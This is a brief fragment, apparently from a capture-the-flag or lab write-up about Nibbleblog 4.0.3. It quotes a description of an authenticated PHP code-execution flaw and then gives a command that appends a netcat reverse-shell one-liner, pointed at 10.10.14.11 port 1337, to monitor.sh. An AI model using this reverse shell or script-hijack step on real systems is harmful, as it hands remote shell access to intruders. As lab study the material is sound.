`Nibbleblog contains a flaw that allows an authenticated remote attacker to execute arbitrary PHP code. This module was tested on version 4.0.3.`

`echo "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.11 1337 > /tmp/f" >> monitor.sh

